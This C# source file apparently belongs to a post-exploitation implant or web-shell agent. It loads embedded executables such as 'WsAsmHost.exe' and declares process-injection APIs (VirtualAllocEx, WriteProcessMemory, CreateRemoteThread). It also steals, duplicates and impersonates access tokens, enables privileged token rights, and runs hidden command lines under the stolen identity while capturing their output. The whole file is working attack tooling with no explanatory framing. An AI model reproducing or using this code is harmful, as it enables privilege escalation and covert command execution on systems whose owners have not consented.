using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public static class Res
    {
        public static byte[] Read(string name)
        {
            if (string.Equals(name, "WsAsmHost.exe", StringComparison.OrdinalIgnoreCase)
                && Environment.Version.Major >= 4)
            {
                byte[] h4 = ReadRaw("WsAsmHost4.exe");
                if (h4 != null && h4.Length > 0) return h4;
            }
            return ReadRaw(name);
        }

        public static byte[] ReadRaw(string name)
        {
            try
            {
                Assembly asm = Assembly.GetExecutingAssembly();
                Stream s = asm.GetManifestResourceStream(name);
                if (s == null)
                {
                    string[] names = asm.GetManifestResourceNames();
                    for (int i = 0; i < names.Length; i++)
                    {
                        if (names[i].EndsWith(name, StringComparison.OrdinalIgnoreCase))
                        {
                            s = asm.GetManifestResourceStream(names[i]);
                            break;
                        }
                    }
                }
                if (s == null) return null;
                using (s)
                {
                    MemoryStream ms = new MemoryStream();
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = s.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
                    return ms.ToArray();
                }
            }
            catch (Exception)
            {
                return null;
            }
        }
    }

    public static class Win32
    {
        public const uint MEM_COMMIT = 0x1000;
        public const uint MEM_RESERVE = 0x2000;
        public const uint MEM_RELEASE = 0x8000;
        public const uint PAGE_READONLY = 0x02;
        public const uint PAGE_READWRITE = 0x04;
        public const uint PAGE_EXECUTE_READ = 0x20;
        public const uint PAGE_EXECUTE_READWRITE = 0x40;
        public const uint CREATE_SUSPENDED = 0x00000004;
        public const uint CREATE_NO_WINDOW = 0x08000000;
        public const uint STARTF_USESTDHANDLES = 0x00000100;
        public const uint TOKEN_ALL_ACCESS = 0xF01FF;
        public const uint TOKEN_QUERY = 0x0008;
        public const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
        public const uint SE_PRIVILEGE_ENABLED = 0x2;
        public const int SECURITY_IMPERSONATION = 2;
        public const int TOKEN_IMPERSONATION = 2;
        public const int TOKEN_PRIMARY = 1;
        public const uint HANDLE_FLAG_INHERIT = 0x00000001;
        public const uint PROCESS_TERMINATE = 0x0001;
        public const uint PROCESS_CREATE_THREAD = 0x0002;
        public const uint PROCESS_VM_OPERATION = 0x0008;
        public const uint PROCESS_VM_WRITE = 0x0020;
        public const uint PROCESS_VM_READ = 0x0010;
        public const uint PROCESS_QUERY_INFORMATION = 0x0400;

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        public struct STARTUPINFO
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX;
            public int dwY;
            public int dwXSize;
            public int dwYSize;
            public int dwXCountChars;
            public int dwYCountChars;
            public int dwFillAttribute;
            public int dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct SECURITY_ATTRIBUTES
        {
            public int nLength;
            public IntPtr lpSecurityDescriptor;
            public int bInheritHandle;
        }

        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        public struct TOKEN_PRIVILEGES
        {
            public uint PrivilegeCount;
            public uint LuidLow;
            public uint LuidHigh;
            public uint Attributes;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct LUID
        {
            public uint LowPart;
            public int HighPart;
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern bool CreateProcessW(string lpApplicationName, StringBuilder lpCommandLine, IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern bool CreateProcessAsUserW(IntPtr hToken, string lpApplicationName, StringBuilder lpCommandLine, IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern bool CreateProcessWithTokenW(IntPtr hToken, uint dwLogonFlags, string lpApplicationName, StringBuilder lpCommandLine, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool CreatePipe(out IntPtr hReadPipe, out IntPtr hWritePipe, ref SECURITY_ATTRIBUTES lpPipeAttributes, uint nSize);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool SetHandleInformation(IntPtr hObject, uint dwMask, uint dwFlags);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool GetExitCodeProcess(IntPtr hProcess, out int lpExitCode);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool TerminateProcess(IntPtr hProcess, uint uExitCode);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern uint ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [DllImport("kernel32.dll")]
        public static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll")]
        public static extern IntPtr GetCurrentThread();

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool FlushInstructionCache(IntPtr hProcess, IntPtr lpBaseAddress, UIntPtr dwSize);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        public static extern IntPtr LoadLibraryA(string lpFileName);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

        [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)]
        public static extern IntPtr GetProcAddressOrdinal(IntPtr hModule, IntPtr ordinal);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool RtlAddFunctionTable(IntPtr functionTable, uint numberOfEntries, IntPtr baseAddress);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool OpenThreadToken(IntPtr threadHandle, uint desiredAccess, bool openAsSelf, out IntPtr tokenHandle);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern bool OpenProcessToken(IntPtr processHandle, uint desiredAccess, out IntPtr tokenHandle);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, int impersonationLevel, int tokenType, out IntPtr phNewToken);

        [DllImport("advapi32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        public static extern bool LookupPrivilegeValueA(string systemName, string name, out LUID luid);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern bool AdjustTokenPrivileges(IntPtr tokenHandle, bool disableAllPrivileges, ref TOKEN_PRIVILEGES newState, int bufferLength, IntPtr previousState, IntPtr returnLength);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern bool ImpersonateLoggedOnUser(IntPtr hToken);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern bool RevertToSelf();

        public static bool EnablePrivilege(IntPtr token, string name)
        {
            if (token == IntPtr.Zero) return false;
            try
            {
                LUID luid;
                if (!LookupPrivilegeValueA(null, name, out luid)) return false;
                TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES();
                tp.PrivilegeCount = 1;
                tp.LuidLow = luid.LowPart;
                tp.LuidHigh = (uint)luid.HighPart;
                tp.Attributes = SE_PRIVILEGE_ENABLED;
                int cb = Marshal.SizeOf(typeof(TOKEN_PRIVILEGES));
                bool ok = AdjustTokenPrivileges(token, false, ref tp, cb, IntPtr.Zero, IntPtr.Zero);
                int err = Marshal.GetLastWin32Error();
                return ok && err == 0;
            }
            catch (Exception)
            {
                return false;
            }
        }

        public static bool CreateInheritablePipe(out IntPtr hRead, out IntPtr hWrite)
        {
            hRead = IntPtr.Zero;
            hWrite = IntPtr.Zero;
            SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
            sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
            sa.lpSecurityDescriptor = IntPtr.Zero;
            sa.bInheritHandle = 1;
            if (!CreatePipe(out hRead, out hWrite, ref sa, 0)) return false;
            SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
            return true;
        }

        public static byte[] DrainPipe(IntPtr hRead, int waitMs)
        {
            MemoryStream ms = new MemoryStream();
            FileStream fs = null;
            try
            {
                fs = new FileStream(hRead, FileAccess.Read, false);
                Thread pump = new Thread(delegate()
                {
                    try
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                        {
                            lock (ms) { ms.Write(buf, 0, n); }
                        }
                    }
                    catch (Exception)
                    {
                    }
                });
                pump.IsBackground = true;
                pump.Start();
                pump.Join(waitMs > 0 ? waitMs : 1);
            }
            catch (Exception)
            {
            }
            lock (ms) { return ms.ToArray(); }
        }

        public static byte[] ReadPipeWait(IntPtr hRead, int waitMs)
        {
            // Non-blocking drain loop (PeekNamedPipe) mirroring the native helper.
            MemoryStream ms = new MemoryStream();
            byte[] buf = new byte[4096];
            Stopwatch sw = Stopwatch.StartNew();
            for (;;)
            {
                uint avail = 0;
                if (!PeekNamedPipe(hRead, IntPtr.Zero, 0, IntPtr.Zero, out avail, IntPtr.Zero)) break;
                if (avail > 0)
                {
                    uint got = 0;
                    if (!ReadFile(hRead, buf, (uint)Math.Min((uint)buf.Length, avail), out got, IntPtr.Zero)) break;
                    if (got == 0) break;
                    ms.Write(buf, 0, (int)got);
                    continue;
                }
                if (waitMs <= 0) break;
                if (sw.ElapsedMilliseconds >= waitMs) break;
                Thread.Sleep(50);
            }
            return ms.ToArray();
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool PeekNamedPipe(IntPtr hNamedPipe, IntPtr lpBuffer, uint nBufferSize, IntPtr lpBytesRead, out uint lpTotalBytesAvail, IntPtr lpBytesLeftThisMessage);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool ReadFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToRead, out uint lpNumberOfBytesRead, IntPtr lpOverlapped);
    }

    public static class TokenCtx
    {
        private static readonly object Sync = new object();
        public static IntPtr Token = IntPtr.Zero;
        public static string ActiveTool = "";
        public static string ActiveCtx = "";
        public static string ActivePrincipal = "";
        public static string ActiveHandle = "";

        public static bool IsActive()
        {
            lock (Sync) { return Token != IntPtr.Zero; }
        }

        public static bool Enter()
        {
            IntPtr tok;
            lock (Sync) { tok = Token; }
            if (tok == IntPtr.Zero) return false;
            try { return Win32.ImpersonateLoggedOnUser(tok); }
            catch (Exception) { return false; }
        }

        public static void Leave()
        {
            try { Win32.RevertToSelf(); } catch (Exception) { }
        }

        public static void SetToken(IntPtr tok, string tool, string ctx, string principal)
        {
            lock (Sync)
            {
                Token = tok;
                ActiveTool = tool;
                ActiveCtx = ctx;
                ActivePrincipal = principal;
                ActiveHandle = "0x" + tok.ToInt64().ToString("x");
            }
        }

        public static void Clear()
        {
            lock (Sync)
            {
                Token = IntPtr.Zero;
                ActiveTool = "";
                ActiveCtx = "";
                ActivePrincipal = "";
                ActiveHandle = "";
            }
        }

        public static string CurrentUserNameOf(IntPtr tok)
        {
            try
            {
                if (Win32.ImpersonateLoggedOnUser(tok))
                {
                    try { return WindowsIdentity.GetCurrent().Name; }
                    finally { Win32.RevertToSelf(); }
                }
            }
            catch (Exception)
            {
            }
            return "";
        }

        /// <summary>Create a process under the active token (or plain CreateProcess when none).</summary>
        public static bool CreateProcess(StringBuilder cmdline, bool inherit, uint flags, ref Win32.STARTUPINFO si, string workdir, out Win32.PROCESS_INFORMATION pi, out string err)
        {
            pi = new Win32.PROCESS_INFORMATION();
            err = "";
            IntPtr tok;
            lock (Sync) { tok = Token; }
            string wd = (workdir != null && workdir.Length > 0) ? workdir : null;
            if (tok == IntPtr.Zero)
            {
                if (Win32.CreateProcessW(null, cmdline, IntPtr.Zero, IntPtr.Zero, inherit, flags, IntPtr.Zero, wd, ref si, out pi)) return true;
                err = "CreateProcessW failed errcode:" + Marshal.GetLastWin32Error();
                return false;
            }
            IntPtr thrTok = IntPtr.Zero;
            bool hadThreadTok = Win32.OpenThreadToken(Win32.GetCurrentThread(), Win32.TOKEN_QUERY, true, out thrTok);
            if (hadThreadTok && thrTok != IntPtr.Zero) Win32.CloseHandle(thrTok);
            bool didImp = false;
            if (!hadThreadTok && Win32.ImpersonateLoggedOnUser(tok)) didImp = true;
            if (Win32.OpenThreadToken(Win32.GetCurrentThread(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, true, out thrTok) && thrTok != IntPtr.Zero)
            {
                Win32.EnablePrivilege(thrTok, "SeAssignPrimaryTokenPrivilege");
                Win32.EnablePrivilege(thrTok, "SeIncreaseQuotaPrivilege");
                Win32.CloseHandle(thrTok);
            }
            IntPtr procTok = IntPtr.Zero;
            if (Win32.OpenProcessToken(Win32.GetCurrentProcess(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, out procTok) && procTok != IntPtr.Zero)
            {
                Win32.EnablePrivilege(procTok, "SeAssignPrimaryTokenPrivilege");
                Win32.EnablePrivilege(procTok, "SeIncreaseQuotaPrivilege");
                Win32.CloseHandle(procTok);
            }
            bool ok = false;
            uint e = 0;
            IntPtr primary = IntPtr.Zero;
            if (Win32.DuplicateTokenEx(tok, Win32.TOKEN_ALL_ACCESS, IntPtr.Zero, Win32.SECURITY_IMPERSONATION, Win32.TOKEN_PRIMARY, out primary) && primary != IntPtr.Zero)
            {
                ok = Win32.CreateProcessAsUserW(primary, null, cmdline, IntPtr.Zero, IntPtr.Zero, inherit, flags, IntPtr.Zero, wd, ref si, out pi);
                if (!ok) e = (uint)Marshal.GetLastWin32Error();
                Win32.CloseHandle(primary);
            }
            else
            {
                e = (uint)Marshal.GetLastWin32Error();
            }
            if (!ok)
            {
                if (Win32.CreateProcessWithTokenW(tok, 0, null, cmdline, flags, IntPtr.Zero, wd, ref si, out pi)) { ok = true; e = 0; }
                else if (Win32.CreateProcessWithTokenW(tok, 1, null, cmdline, flags, IntPtr.Zero, wd, ref si, out pi)) { ok = true; e = 0; }
            }
            if (didImp) Win32.RevertToSelf();
            if (!ok) err = "CreateProcessAsUserW/WithTokenW failed errcode:" + e;
            return ok;
        }

        /// <summary>Run a command line, capture stdout+stderr through a pipe (token-aware).</summary>
        public static bool RunCapture(String cmdline, string workdir, int timeoutMs, out int exitCode, out byte[] output, out string err)
        {
            exitCode = -1;
            output = new byte[0];
            err = "";
            IntPtr hRead, hWrite;
            if (!Win32.CreateInheritablePipe(out hRead, out hWrite))
            {
                err = "CreatePipe failed errcode:" + Marshal.GetLastWin32Error();
                return false;
            }
            Win32.STARTUPINFO si = new Win32.STARTUPINFO();
            si.cb = Marshal.SizeOf(typeof(Win32.STARTUPINFO));
            si.dwFlags = (int)Win32.STARTF_USESTDHANDLES;
            si.hStdOutput = hWrite;
            si.hStdError = hWrite;
            Win32.PROCESS_INFORMATION pi;
            if (!CreateProcess(new StringBuilder(cmdline), true, Win32.CREATE_NO_WINDOW, ref si, workdir, out pi, out err))
            {
                Win32.CloseHandle(hRead);
                Win32.CloseHandle(hWrite);
                return false;
            }
            Win32.CloseHandle(hWrite);
            FileStream fs = null;
            MemoryStream ms = new MemoryStream();
            Thread pump = null;
            try
            {
                fs = new FileStream(hRead, FileAccess.Read, true);
                pump = new Thread(delegate()
                {
                    try
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                        {
                            lock (ms) { ms.Write(buf, 0, n); }
                        }
                    }
                    catch (Exception)
                    {
                    }
                });
                pump.IsBackground = true;
                pump.Start();
            }
            catch (Exception)
            {
            }
            uint wait = timeoutMs > 0 ? (uint)timeoutMs : 120000u;
            bool exited = Win32.WaitForSingleObject(pi.hProcess, wait) == 0;
            if (!exited)
            {
                Win32.TerminateProcess(pi.hProcess, 1);
                Win32.WaitForSingleObject(pi.hProcess, 500);
            }
            if (pump != null) pump.Join(1500);
            int code;
            if (Win32.GetExitCodeProcess(pi.hProcess, out code)) exitCode = code;
            try { if (fs != null) fs.Close(); } catch (Exception) { }
            Win32.CloseHandle(hRead);
            Win32.CloseHandle(pi.hThread);
            Win32.CloseHandle(pi.hProcess);
            lock (ms) { output = ms.ToArray(); }
            return true;
        }
    }

}
